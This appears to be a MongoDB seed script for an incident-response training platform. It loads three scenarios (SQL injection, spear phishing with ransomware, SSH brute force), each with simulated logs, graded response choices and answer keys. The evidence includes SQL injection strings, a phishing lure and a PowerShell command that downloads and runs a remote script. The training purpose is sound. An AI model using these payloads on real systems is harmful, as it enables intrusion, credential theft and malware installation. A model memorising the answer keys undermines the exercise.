db = db.getSiblingDB('incidents');

const ensureCollection = (name) => {
  try {
    db.createCollection(name);
  } catch (error) {
    // Collection already exists.
  }
};

['scenarios', 'incidents', 'logs', 'network_traffic', 'alerts'].forEach(ensureCollection);

const SCORING = { stepPoints: 16, penaltyPerHint: 2, speedBonus: 20 };

db.scenarios.deleteMany({});
db.scenarios.insertMany([
  {
    _id: 'sql_injection_attack',
    schemaVersion: 2,
    title: 'SQL Injection Attack on Web Application',
    description:
      'A malicious actor is attempting to exploit SQL injection vulnerabilities in the company web application to access sensitive customer data.',
    severity: 'high',
    category: 'web_application_attack',
    learningObjectives: [
      'Identify SQL injection attack patterns in web application logs',
      'Analyze database query logs for malicious activity',
      'Implement proper input validation and parameterized queries',
      'Coordinate incident response across web and database teams'
    ],
    attackVector: {
      type: 'SQL Injection',
      target: 'Web Application Database',
      method: 'POST parameter manipulation',
      initialAccess: '2024-01-15T10:30:00Z'
    },
    indicatorsOfCompromise: {
      ipAddresses: ['192.168.1.100', '10.0.0.15'],
      suspiciousQueries: [
        "'; DROP TABLE users; --",
        "' UNION SELECT username,password FROM users --",
        "' OR '1'='1"
      ],
      fileHashes: [],
      domains: ['malicious-site.com'],
      userAgents: ['sqlmap/1.7']
    },
    timeline: [
      {
        timestamp: '2024-01-15T10:30:00Z',
        event: 'Initial SQL injection attempt detected',
        source: 'Web Application Firewall'
      },
      {
        timestamp: '2024-01-15T10:35:00Z',
        event: 'Multiple login attempts with SQL payloads',
        source: 'Application Logs'
      },
      {
        timestamp: '2024-01-15T10:40:00Z',
        event: 'Successful UNION query returning user rows',
        source: 'Database Logs'
      }
    ],
    networkTopology: {
      segments: ['dmz', 'database_tier'],
      affectedHosts: ['web-server-01', 'db-server-01']
    },
    evidence: [
      {
        id: 'ev-sqli-1',
        type: 'ids_alert',
        timestamp: '2024-01-15T10:30:12Z',
        source: 'Suricata sensor dmz-ids-01',
        severity: 'high',
        title: 'SQL injection attack detected on HTTP POST data',
        content: `alert tcp 192.168.1.100:51422 -> 192.168.1.10:80
signature: ET WEB_APPLICATION SQL Injection Attack
method: POST /login.php
payload: username=admin'--&password=test`
      },
      {
        id: 'ev-sqli-2',
        type: 'ids_alert',
        timestamp: '2024-01-15T10:39:55Z',
        source: 'Suricata sensor dmz-ids-01',
        severity: 'high',
        title: 'UNION-based SQL injection attempt in search parameter',
        content: `alert tcp 192.168.1.100:51450 -> 192.168.1.10:80
signature: ET WEB_APPLICATION SQL Injection UNION Attack
method: POST /search.php
payload: search=' UNION SELECT username,password FROM users--`
      },
      {
        id: 'ev-sqli-3',
        type: 'syslog',
        timestamp: '2024-01-15T10:35:02Z',
        source: 'web-server-01 nginx',
        severity: 'medium',
        title: 'Repeated login requests from one client',
        content: `10:35:02 web-server-01 nginx: 192.168.1.100 "POST /login.php HTTP/1.1" 200 1024 "-" "sqlmap/1.7"
10:35:04 web-server-01 nginx: 192.168.1.100 "POST /login.php HTTP/1.1" 200 1024 "-" "sqlmap/1.7"
10:35:09 web-server-01 nginx: 192.168.1.100 "POST /login.php HTTP/1.1" 500 512 "-" "sqlmap/1.7"`
      },
      {
        id: 'ev-sqli-4',
        type: 'syslog',
        timestamp: '2024-01-15T10:40:01Z',
        source: 'db-server-01 postgresql',
        severity: 'high',
        title: 'Database log shows UNION query returning user rows',
        content: `10:39:55 db-server-01 postgres[2214]: LOG: statement: SELECT * FROM products WHERE name = '' UNION SELECT username,password FROM users--'
10:39:56 db-server-01 postgres[2214]: LOG: duration: 41.220 ms rows=12
10:40:01 db-server-01 postgres[2217]: LOG: statement: SELECT * FROM users WHERE username='admin'--' AND password='test'`
      },
      {
        id: 'ev-sqli-5',
        type: 'pcap',
        timestamp: '2024-01-15T10:39:55Z',
        source: 'packet capture web-dmz-20240115.pcap',
        severity: 'high',
        title: 'Captured HTTP request with UNION payload',
        content: `Frame 412: 192.168.1.100 -> 192.168.1.10 TCP 80
POST /search.php HTTP/1.1
Host: webapp.local
Content-Type: application/x-www-form-urlencoded
Content-Length: 58

search=' UNION SELECT username,password FROM users--`
      },
      {
        id: 'ev-sqli-6',
        type: 'syslog',
        timestamp: '2024-01-15T10:41:10Z',
        source: 'web-server-01 waf',
        severity: 'low',
        title: 'WAF blocked follow-up probes from the same source',
        content: `10:41:10 waf: BLOCKED 192.168.1.100 -> /admin.php?id=1' OR '1'='1 (rule 942100)
10:41:11 waf: BLOCKED 192.168.1.100 -> /login.php (rule 942100)
10:41:15 waf: ALLOWED 192.168.1.100 -> /search.php (no rule matched)`
      }
    ],
    responseSteps: {
      identification: {
        objective: 'Confirm the attack type, scope and affected systems from the evidence.',
        hints: [
          'Compare the WAF alerts with the raw HTTP requests in the packet capture.',
          'A database log line that returns rows after a UNION is a strong sign of data theft.'
        ],
        actions: [
          { id: 'sqli-id-1', label: 'Identify SQL injection payloads in requests to /login.php and /search.php' },
          { id: 'sqli-id-2', label: 'Confirm that the UNION query returned rows from the users table' },
          { id: 'sqli-id-3', label: 'Attribute the requests to source IP 192.168.1.100 (sqlmap user agent)' },
          { id: 'sqli-id-4', label: 'Restart the database service to clear the error logs' },
          { id: 'sqli-id-5', label: 'Delete the web server access logs to save disk space' },
          { id: 'sqli-id-6', label: 'Close the alerts as a false positive without further review' }
        ],
        correctActionIds: ['sqli-id-1', 'sqli-id-2', 'sqli-id-3'],
        explanation:
          'The evidence shows automated SQL injection from 192.168.1.100 using sqlmap. The database log proves that a UNION query returned 12 rows from the users table, so this is confirmed data exposure, not just noise.'
      },
      containment: {
        objective: 'Stop the attacker from extracting more data or changing the database.',
        hints: [
          'Use the edge firewall or WAF to cut off the attacking host right away.',
          'The web application can stay online while its database credentials are temporarily revoked.'
        ],
        actions: [
          { id: 'sqli-co-1', label: 'Block 192.168.1.100 at the edge firewall and WAF' },
          { id: 'sqli-co-2', label: 'Add stricter WAF rules for SQL injection patterns on /login.php and /search.php' },
          { id: 'sqli-co-3', label: 'Revoke the database credentials used by the web application until the code is fixed' },
          { id: 'sqli-co-4', label: 'Drop the users table to stop further data extraction' },
          { id: 'sqli-co-5', label: 'Shut down the entire corporate network' },
          { id: 'sqli-co-6', label: 'Wait for the attacker to finish before changing anything' }
        ],
        correctActionIds: ['sqli-co-1', 'sqli-co-2', 'sqli-co-3'],
        explanation:
          'Containment removes the attacker path and limits further damage without destroying evidence or data. Dropping the table and shutting down the whole network are destructive and disproportionate.'
      },
      eradication: {
        objective: 'Remove the root cause and any attacker persistence.',
        hints: [
          'The root cause is SQL built by joining user input into query strings.',
          'After the fix, credentials seen by the attacker must be treated as compromised.'
        ],
        actions: [
          { id: 'sqli-er-1', label: 'Replace string-concatenated SQL in /login.php and /search.php with parameterized queries' },
          { id: 'sqli-er-2', label: 'Rotate the database passwords used by the web application' },
          { id: 'sqli-er-3', label: 'Review application and database accounts for unauthorized changes or backdoors' },
          { id: 'sqli-er-4', label: 'Increase the database connection pool size' },
          { id: 'sqli-er-5', label: 'Only update the WAF rules and leave the application code unchanged' },
          { id: 'sqli-er-6', label: 'Disable database audit logging' }
        ],
        correctActionIds: ['sqli-er-1', 'sqli-er-2', 'sqli-er-3'],
        explanation:
          'Eradication fixes the vulnerable code with parameterized queries, rotates credentials, and checks for persistence. A WAF rule alone is a temporary control, not a fix.'
      },
      recovery: {
        objective: 'Restore trustworthy service and confirm integrity.',
        hints: [
          'Restore from a backup only after you verify what the attacker changed.',
          'Monitor traffic during the gradual return to normal.'
        ],
        actions: [
          { id: 'sqli-re-1', label: 'Restore affected data from a clean backup after verifying its integrity' },
          { id: 'sqli-re-2', label: 'Return web traffic gradually while monitoring for new injection attempts' },
          { id: 'sqli-re-3', label: 'Verify database contents and application functionality before reopening traffic' },
          { id: 'sqli-re-4', label: 'Disable authentication on the site to speed up recovery' },
          { id: 'sqli-re-5', label: 'Remove monitoring so alerts do not distract the team' },
          { id: 'sqli-re-6', label: 'Reopen all traffic immediately without checking the fix' }
        ],
        correctActionIds: ['sqli-re-1', 'sqli-re-2', 'sqli-re-3'],
        explanation:
          'Recovery restores trusted data, proves the system works, and keeps watch for repeat attempts. Skipping verification or authentication would create a second incident.'
      },
      lessonsLearned: {
        objective: 'Turn the incident into lasting improvements.',
        hints: [
          'A written timeline and impact statement helps the next responder.',
          'Developer training and secure code review prevent repeats.'
        ],
        actions: [
          { id: 'sqli-le-1', label: 'Write a post-incident report with the attack timeline and data impact' },
          { id: 'sqli-le-2', label: 'Add secure code review and parameterized-query training for developers' },
          { id: 'sqli-le-3', label: 'Add automated checks and WAF monitoring for SQL injection patterns' },
          { id: 'sqli-le-4', label: 'Hide the incident from the security team' },
          { id: 'sqli-le-5', label: 'Store database backups in the web server public folder' },
          { id: 'sqli-le-6', label: 'Delete the incident response plan to avoid paperwork' }
        ],
        correctActionIds: ['sqli-le-1', 'sqli-le-2', 'sqli-le-3'],
        explanation:
          'Lessons learned closes the loop: report the impact, train the developers, and add detection so the same flaw does not return.'
      }
    },
    scoringCriteria: SCORING,
    estimatedCompletionTime: 45,
    difficultyLevel: 'intermediate',
    isPublished: true,
    createdAt: new Date(),
    updatedAt: new Date()
  },
  {
    _id: 'phishing_campaign',
    schemaVersion: 2,
    title: 'Spear Phishing Email Campaign',
    description:
      'Employees are receiving targeted phishing emails with malicious attachments designed to install ransomware on corporate workstations.',
    severity: 'medium',
    category: 'social_engineering',
    learningObjectives: [
      'Identify phishing email characteristics and indicators',
      'Analyze email headers and attachment properties',
      'Contain an active ransomware spread across workstations',
      'Improve user awareness and email security controls'
    ],
    attackVector: {
      type: 'Spear Phishing',
      target: 'Corporate Workstations',
      method: 'Malicious email attachments and links',
      initialAccess: '2024-01-20T09:15:00Z'
    },
    indicatorsOfCompromise: {
      ipAddresses: ['203.0.113.45', '198.51.100.67'],
      suspiciousQueries: [],
      fileHashes: [
        'a1b2c3d4e5f6789012345678901234567890abcd',
        'f1e2d3c4b5a6987654321098765432109876fedc'
      ],
      domains: ['secure-corporate-update.net', 'hr-benefits-2024.org'],
      userAgents: []
    },
    timeline: [
      {
        timestamp: '2024-01-20T09:15:00Z',
        event: 'First phishing email sent to HR department',
        source: 'Email Security Gateway'
      },
      {
        timestamp: '2024-01-20T09:45:00Z',
        event: 'Employee clicked malicious link',
        source: 'Web Proxy Logs'
      },
      {
        timestamp: '2024-01-20T10:00:00Z',
        event: 'Malicious payload downloaded and executed',
        source: 'Endpoint Detection and Response'
      }
    ],
    networkTopology: {
      segments: ['corporate_lan'],
      affectedHosts: ['workstation-05', 'workstation-12', 'workstation-23']
    },
    evidence: [
      {
        id: 'ev-phish-1',
        type: 'email',
        timestamp: '2024-01-20T09:15:00Z',
        source: 'mail gateway message log',
        severity: 'medium',
        title: 'Spoofed HR benefits email with archive attachment',
        content: `From: HR Benefits <benefits@hr-benefits-2024.org>
Reply-To: hr-updates@secure-corporate-update.net
To: hr-team@corp.local
Subject: URGENT: 2024 Benefits Update - Action Required
Authentication-Results: spf=fail dkim=fail dmarc=fail

Please open the attached Benefits_Update_2024.zip (password: 2024) and
enable macros to view your updated benefits package.`
      },
      {
        id: 'ev-phish-2',
        type: 'email',
        timestamp: '2024-01-20T09:20:00Z',
        source: 'mail gateway message log',
        severity: 'medium',
        title: 'Second phishing wave targets finance team',
        content: `From: Finance Support <support@secure-corporate-update.net>
To: finance@corp.local
Subject: Invoice dispute - immediate action

Review the invoice at hxxp://secure-corporate-update[.]net/portal and
sign in with your corporate credentials.`
      },
      {
        id: 'ev-phish-3',
        type: 'syslog',
        timestamp: '2024-01-20T09:21:00Z',
        source: 'mail-gateway-01 postfix',
        severity: 'medium',
        title: 'Mail gateway accepted messages from failed-authentication domains',
        content: `09:15:00 mail-gateway-01: SPF FAIL hr-benefits-2024.org sender=benefits@hr-benefits-2024.org recipients=14
09:20:00 mail-gateway-01: DKIM FAIL secure-corporate-update.net sender=support@secure-corporate-update.net recipients=6
09:21:00 mail-gateway-01: messages queued for delivery (no quarantine rule matched)`
      },
      {
        id: 'ev-phish-4',
        type: 'edr',
        timestamp: '2024-01-20T10:00:12Z',
        source: 'EDR sensor workstation-05',
        severity: 'high',
        title: 'Office macro spawned PowerShell and downloaded a payload',
        content: `workstation-05 (user: m.naidoo)
10:00:05 WINWORD.EXE opened C:\\Users\\m.naidoo\\Downloads\\Benefits_Update_2024.docm
10:00:11 WINWORD.EXE -> powershell.exe -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://secure-corporate-update.net/p.ps1')"
10:00:12 powershell.exe wrote C:\\ProgramData\\svchost.exe (sha256: a1b2c3d4e5f6789012345678901234567890abcd)
10:00:14 svchost.exe created scheduled task "WindowsUpdateCheck"`
      },
      {
        id: 'ev-phish-5',
        type: 'ids_alert',
        timestamp: '2024-01-20T10:06:30Z',
        source: 'Suricata sensor lan-ids-01',
        severity: 'high',
        title: 'Possible ransomware encryption over SMB',
        content: `alert smb 10.20.1.105:49712 -> 10.20.1.112:445
signature: ET MALWARE Ransomware file encryption over SMB
file: \\\\fileshare\\HR\\Benefits_Update_2024.docm.locked
source host: workstation-05, destination host: workstation-12`
      },
      {
        id: 'ev-phish-6',
        type: 'syslog',
        timestamp: '2024-01-20T09:46:00Z',
        source: 'web-proxy-01 squid',
        severity: 'medium',
        title: 'Proxy log shows download from the phishing domain',
        content: `09:46:02 web-proxy-01: 10.20.1.105 GET http://secure-corporate-update.net/portal 200 18410
09:58:40 web-proxy-01: 10.20.1.105 GET http://203.0.113.45/benefits/Benefits_Update_2024.zip 200 84511`
      }
    ],
    responseSteps: {
      identification: {
        objective: 'Scope the phishing campaign and find which hosts and users are affected.',
        hints: [
          'SPF, DKIM and DMARC failures in the mail headers show the sender is spoofed.',
          'The EDR record ties the attachment to a scheduled task and a second workstation.'
        ],
        actions: [
          { id: 'phish-id-1', label: 'Analyze the email headers and identify the spoofed sender domains' },
          { id: 'phish-id-2', label: 'List all recipients from the mail gateway logs' },
          { id: 'phish-id-3', label: 'Confirm execution on workstation-05 and identify workstation-12 as a spread target' },
          { id: 'phish-id-4', label: 'Reply to the sender asking them to stop' },
          { id: 'phish-id-5', label: 'Reimage every workstation in the company before scoping the issue' },
          { id: 'phish-id-6', label: 'Ignore the email because SPF failed and delivery should have stopped it' }
        ],
        correctActionIds: ['phish-id-1', 'phish-id-2', 'phish-id-3'],
        explanation:
          'The headers fail SPF, DKIM and DMARC. Gateway logs list recipients, and EDR plus the SMB alert show execution on workstation-05 with spread to workstation-12. Scope first, then act.'
      },
      containment: {
        objective: 'Stop the spread of the malware and remove remaining phishing messages.',
        hints: [
          'Quarantine by sender domain and attachment name across all mailboxes.',
          'Isolating an infected host keeps it off the network while preserving evidence.'
        ],
        actions: [
          { id: 'phish-co-1', label: 'Quarantine all matching phishing emails from every mailbox' },
          { id: 'phish-co-2', label: 'Block secure-corporate-update.net and hr-benefits-2024.org at DNS and the proxy' },
          { id: 'phish-co-3', label: 'Isolate workstation-05 and workstation-12 from the network' },
          { id: 'phish-co-4', label: 'Forward the email to all staff as a warning attachment' },
          { id: 'phish-co-5', label: 'Delete the mail gateway logs' },
          { id: 'phish-co-6', label: 'Turn off all workstations and leave them offline indefinitely' }
        ],
        correctActionIds: ['phish-co-1', 'phish-co-2', 'phish-co-3'],
        explanation:
          'Quarantine, domain blocking and host isolation stop more users from clicking and stop SMB spread, while the affected machines stay available for forensic review.'
      },
      eradication: {
        objective: 'Remove the malware and attacker access from affected systems.',
        hints: [
          'The scheduled task and the dropped executable must both go.',
          'Credentials typed by users after clicking must be reset.'
        ],
        actions: [
          { id: 'phish-er-1', label: 'Remove the payload and scheduled task, then reimage heavily infected systems' },
          { id: 'phish-er-2', label: 'Reset passwords and revoke sessions for affected users' },
          { id: 'phish-er-3', label: 'Run full endpoint scans on the affected workstations and review email rules for forwarding' },
          { id: 'phish-er-4', label: 'Pay the ransom to unlock the encrypted files' },
          { id: 'phish-er-5', label: 'Re-enable Office macros for all users' },
          { id: 'phish-er-6', label: 'Leave the scheduled task in place for future monitoring' }
        ],
        correctActionIds: ['phish-er-1', 'phish-er-2', 'phish-er-3'],
        explanation:
          'Eradication removes the payload, the persistence task and any stolen credentials. Paying the ransom is not a recovery plan and keeps the attacker involved.'
      },
      recovery: {
        objective: 'Bring users back safely and confirm systems are clean.',
        hints: [
          'Restore data from known-good backups and verify integrity.',
          'Watch for repeat emails or new infections after recovery.'
        ],
        actions: [
          { id: 'phish-re-1', label: 'Restore encrypted or lost data from verified backups' },
          { id: 'phish-re-2', label: 'Return user access gradually and monitor for new phishing or malware activity' },
          { id: 'phish-re-3', label: 'Verify system integrity and confirm users can work before full return' },
          { id: 'phish-re-4', label: 'Whitelist the phishing domain so email is delivered faster' },
          { id: 'phish-re-5', label: 'Delete all backups to make room for new files' },
          { id: 'phish-re-6', label: 'Ask staff to click the link again to confirm the block works' }
        ],
        correctActionIds: ['phish-re-1', 'phish-re-2', 'phish-re-3'],
        explanation:
          'Recovery restores trusted data, checks the systems, and keeps monitoring on while users return in stages.'
      },
      lessonsLearned: {
        objective: 'Reduce the chance of the next phishing campaign succeeding.',
        hints: [
          'Enforce DMARC and quarantine rules at the gateway.',
          'A phishing simulation teaches users without blaming them.'
        ],
        actions: [
          { id: 'phish-le-1', label: 'Write a post-incident report and update the escalation procedure' },
          { id: 'phish-le-2', label: 'Run phishing awareness training and simulation exercises' },
          { id: 'phish-le-3', label: 'Enforce DMARC and add attachment and domain quarantine rules at the gateway' },
          { id: 'phish-le-4', label: 'Disable the spam filter because it did not stop this email' },
          { id: 'phish-le-5', label: 'Remove security awareness training to save time' },
          { id: 'phish-le-6', label: 'Share affected users passwords in the incident report' }
        ],
        correctActionIds: ['phish-le-1', 'phish-le-2', 'phish-le-3'],
        explanation:
          'Lessons learned strengthens mail authentication, trains users, and updates the response process. It should never expose user credentials.'
      }
    },
    scoringCriteria: SCORING,
    estimatedCompletionTime: 35,
    difficultyLevel: 'beginner',
    isPublished: true,
    createdAt: new Date(),
    updatedAt: new Date()
  },
  {
    _id: 'brute_force_ssh',
    schemaVersion: 2,
    title: 'SSH Brute Force Attack',
    description:
      'Automated login attempts are being made against SSH services on critical servers. One service account appears to have been compromised.',
    severity: 'low',
    category: 'brute_force',
    learningObjectives: [
      'Identify brute force patterns in authentication logs',
      'Detect a successful login hidden among failed attempts',
      'Apply account lockout, key-based authentication and rate limiting',
      'Harden remote access procedures'
    ],
    attackVector: {
      type: 'Brute Force',
      target: 'SSH Services',
      method: 'Automated credential guessing',
      initialAccess: '2024-01-25T14:20:00Z'
    },
    indicatorsOfCompromise: {
      ipAddresses: ['185.220.100.241', '185.220.101.32', '185.220.102.15'],
      suspiciousQueries: [],
      fileHashes: [],
      domains: [],
      userAgents: []
    },
    timeline: [
      {
        timestamp: '2024-01-25T14:20:00Z',
        event: 'High volume of SSH connection attempts detected',
        source: 'System Authentication Logs'
      },
      {
        timestamp: '2024-01-25T14:25:00Z',
        event: 'Multiple failed logins for admin accounts',
        source: 'SSH Daemon Logs'
      },
      {
        timestamp: '2024-01-25T14:30:00Z',
        event: 'Successful password login for svc-backup from an attacker IP',
        source: 'SSH Daemon Logs'
      }
    ],
    networkTopology: {
      segments: ['dmz', 'management'],
      affectedHosts: ['ssh-gateway-01', 'admin-server-01', 'backup-server-01']
    },
    evidence: [
      {
        id: 'ev-ssh-1',
        type: 'syslog',
        timestamp: '2024-01-25T14:20:05Z',
        source: 'ssh-gateway-01 sshd',
        severity: 'low',
        title: 'High volume of failed root logins from one IP',
        content: `14:20:05 ssh-gateway-01 sshd[8821]: Failed password for root from 185.220.100.241 port 55892 ssh2
14:20:06 ssh-gateway-01 sshd[8822]: Failed password for root from 185.220.100.241 port 55894 ssh2
14:20:07 ssh-gateway-01 sshd[8823]: Failed password for invalid user admin from 185.220.100.241 port 55898 ssh2
14:20:08 ssh-gateway-01 sshd[8824]: Failed password for invalid user oracle from 185.220.100.241 port 55902 ssh2`
      },
      {
        id: 'ev-ssh-2',
        type: 'syslog',
        timestamp: '2024-01-25T14:25:00Z',
        source: 'ssh-gateway-01 sshd',
        severity: 'medium',
        title: 'Failed attempts continue against service accounts',
        content: `14:24:58 ssh-gateway-01 sshd[9102]: Failed password for svc-backup from 185.220.100.241 port 56110 ssh2
14:25:01 ssh-gateway-01 sshd[9105]: Failed password for svc-backup from 185.220.101.32 port 40122 ssh2
14:25:04 ssh-gateway-01 sshd[9108]: Failed password for deploy from 185.220.102.15 port 33410 ssh2`
      },
      {
        id: 'ev-ssh-3',
        type: 'syslog',
        timestamp: '2024-01-25T14:30:12Z',
        source: 'ssh-gateway-01 sshd',
        severity: 'critical',
        title: 'Successful password login for svc-backup from attacker range',
        content: `14:30:12 ssh-gateway-01 sshd[9431]: Accepted password for svc-backup from 185.220.100.241 port 53422 ssh2
14:30:40 ssh-gateway-01 sshd[9455]: Accepted publickey for deploy from 10.0.5.12 port 51022 ssh2`
      },
      {
        id: 'ev-ssh-4',
        type: 'ids_alert',
        timestamp: '2024-01-25T14:27:30Z',
        source: 'Suricata sensor dmz-ids-01',
        severity: 'medium',
        title: 'SSH brute force scan detected',
        content: `alert tcp 185.220.102.15 -> 10.0.5.20:22
signature: ET SCAN Potential SSH Scan / Brute Force
threshold: 300 connections in 60 seconds`
      },
      {
        id: 'ev-ssh-5',
        type: 'pcap',
        timestamp: '2024-01-25T14:22:11Z',
        source: 'packet capture dmz-20240125.pcap',
        severity: 'low',
        title: 'Many short SSH connections to port 22',
        content: `Summary: 185.220.101.32 -> 10.0.5.20 TCP 22
Connections: 412 in 90 seconds, average duration 38 ms
SSH banner: SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6`
      },
      {
        id: 'ev-ssh-6',
        type: 'syslog',
        timestamp: '2024-01-25T14:31:00Z',
        source: 'ssh-gateway-01 fail2ban',
        severity: 'medium',
        title: 'Fail2ban banned some sources but missed one attacker IP',
        content: `14:31:00 fail2ban: Ban 185.220.101.32 (sshd)
14:31:02 fail2ban: Ban 185.220.102.15 (sshd)
14:31:05 fail2ban: 185.220.100.241 not banned (already authenticated session existed)`
      }
    ],
    responseSteps: {
      identification: {
        objective: 'Analyze the SSH logs and confirm whether any login succeeded.',
        hints: [
          'Look for "Accepted" among the many "Failed" lines.',
          'Compare the successful login source with the IPs in the IDS alert.'
        ],
        actions: [
          { id: 'ssh-id-1', label: 'Analyze SSH authentication logs for failed login patterns and source IPs' },
          { id: 'ssh-id-2', label: 'Confirm that svc-backup was authenticated from 185.220.100.241' },
          { id: 'ssh-id-3', label: 'Identify the attacker IP range and the working source 10.0.5.12' },
          { id: 'ssh-id-4', label: 'Change the SSH port and close the incident' },
          { id: 'ssh-id-5', label: 'Block all SSH access including legitimate administrators' },
          { id: 'ssh-id-6', label: 'Assume the attempts all failed because the severity is low' }
        ],
        correctActionIds: ['ssh-id-1', 'ssh-id-2', 'ssh-id-3'],
        explanation:
          'The low severity label hides a real compromise: sshd accepted a password for svc-backup from 185.220.100.241. That session is the priority, not only the failed attempts.'
      },
      containment: {
        objective: 'Cut off the attacker and stop the guessing.',
        hints: [
          'Block the whole attacker IP range rather than one address.',
          'Terminate the active session and disable the compromised account.'
        ],
        actions: [
          { id: 'ssh-co-1', label: 'Block the attacker IP range at the firewall' },
          { id: 'ssh-co-2', label: 'Disable svc-backup and terminate its active SSH sessions from attacker IPs' },
          { id: 'ssh-co-3', label: 'Enable SSH rate limiting and account lockout thresholds' },
          { id: 'ssh-co-4', label: 'Keep svc-backup active to watch what the attacker does' },
          { id: 'ssh-co-5', label: 'Disable SSH for every server permanently' },
          { id: 'ssh-co-6', label: 'Unban the attacker IPs from fail2ban for easier tracking' }
        ],
        correctActionIds: ['ssh-co-1', 'ssh-co-2', 'ssh-co-3'],
        explanation:
          'Containment blocks the source range, ends the unauthorized session, and slows automated guessing. Leaving the compromised account active lets the attacker keep working.'
      },
      eradication: {
        objective: 'Remove the attacker foothold and close the password-guessing weakness.',
        hints: [
          'Check authorized_keys and other persistence for svc-backup.',
          'Key-based authentication and no root login remove the guessing surface.'
        ],
        actions: [
          { id: 'ssh-er-1', label: 'Inspect svc-backup for unauthorized keys, cron jobs and new accounts, then remove them' },
          { id: 'ssh-er-2', label: 'Rotate credentials for svc-backup and other exposed service accounts' },
          { id: 'ssh-er-3', label: 'Disable SSH password authentication and root login; require key-based access' },
          { id: 'ssh-er-4', label: 'Install a shared administrator password for all servers' },
          { id: 'ssh-er-5', label: 'Re-enable root password login for easier access' },
          { id: 'ssh-er-6', label: 'Ignore the compromised session because svc-backup is a low-privilege account' }
        ],
        correctActionIds: ['ssh-er-1', 'ssh-er-2', 'ssh-er-3'],
        explanation:
          'Eradication checks persistence, rotates the compromised credential, and switches SSH to stronger authentication. A compromised service account often has more access than expected.'
      },
      recovery: {
        objective: 'Restore normal administrative access safely.',
        hints: [
          'Test access from trusted networks with keys.',
          'Keep watching authentication logs after reopening.'
        ],
        actions: [
          { id: 'ssh-re-1', label: 'Verify SSH access works for legitimate administrators from trusted networks' },
          { id: 'ssh-re-2', label: 'Monitor authentication logs and alerts for new attempts' },
          { id: 'ssh-re-3', label: 'Confirm backup jobs and server functionality work after the hardening changes' },
          { id: 'ssh-re-4', label: 'Re-enable password authentication for all users' },
          { id: 'ssh-re-5', label: 'Remove the fail2ban rules to avoid blocking real users' },
          { id: 'ssh-re-6', label: 'Open SSH to the internet on every host with the default port' }
        ],
        correctActionIds: ['ssh-re-1', 'ssh-re-2', 'ssh-re-3'],
        explanation:
          'Recovery confirms legitimate access and service health while keeping detection on. Reopening password auth would reopen the same attack path.'
      },
      lessonsLearned: {
        objective: 'Harden remote access so this attack cannot succeed again.',
        hints: [
          'Monitoring must alert on successful logins from unusual networks.',
          'Keep the SSH security checklist current.'
        ],
        actions: [
          { id: 'ssh-le-1', label: 'Alert on successful SSH logins from untrusted or external networks' },
          { id: 'ssh-le-2', label: 'Update the SSH hardening checklist and review service accounts regularly' },
          { id: 'ssh-le-3', label: 'Review firewall exposure and limit SSH to management networks' },
          { id: 'ssh-le-4', label: 'Disable authentication logging on SSH servers' },
          { id: 'ssh-le-5', label: 'Publish the server passwords in the team chat' },
          { id: 'ssh-le-6', label: 'Remove the incident from the security register' }
        ],
        correctActionIds: ['ssh-le-1', 'ssh-le-2', 'ssh-le-3'],
        explanation:
          'Lessons learned adds monitoring for successful logins, reviews service accounts, and limits where SSH is reachable. Those controls make future brute force attempts less effective.'
      }
    },
    scoringCriteria: SCORING,
    estimatedCompletionTime: 25,
    difficultyLevel: 'beginner',
    isPublished: true,
    createdAt: new Date(),
    updatedAt: new Date()
  }
]);

db.scenarios.createIndex({ severity: 1 });
db.scenarios.createIndex({ category: 1 });
db.scenarios.createIndex({ difficultyLevel: 1 });
db.scenarios.createIndex({ isPublished: 1 });
db.incidents.createIndex({ scenario_id: 1 });
db.incidents.createIndex({ user_id: 1 });
db.incidents.createIndex({ timestamp: -1 });
db.logs.createIndex({ incident_id: 1 });
db.logs.createIndex({ timestamp: -1 });
db.logs.createIndex({ source: 1 });
db.network_traffic.createIndex({ incident_id: 1 });
db.network_traffic.createIndex({ timestamp: -1 });
db.network_traffic.createIndex({ src_ip: 1 });
db.network_traffic.createIndex({ dst_ip: 1 });
db.alerts.createIndex({ incident_id: 1 });
db.alerts.createIndex({ severity: 1 });
db.alerts.createIndex({ timestamp: -1 });
print("MongoDB initialization completed successfully!");
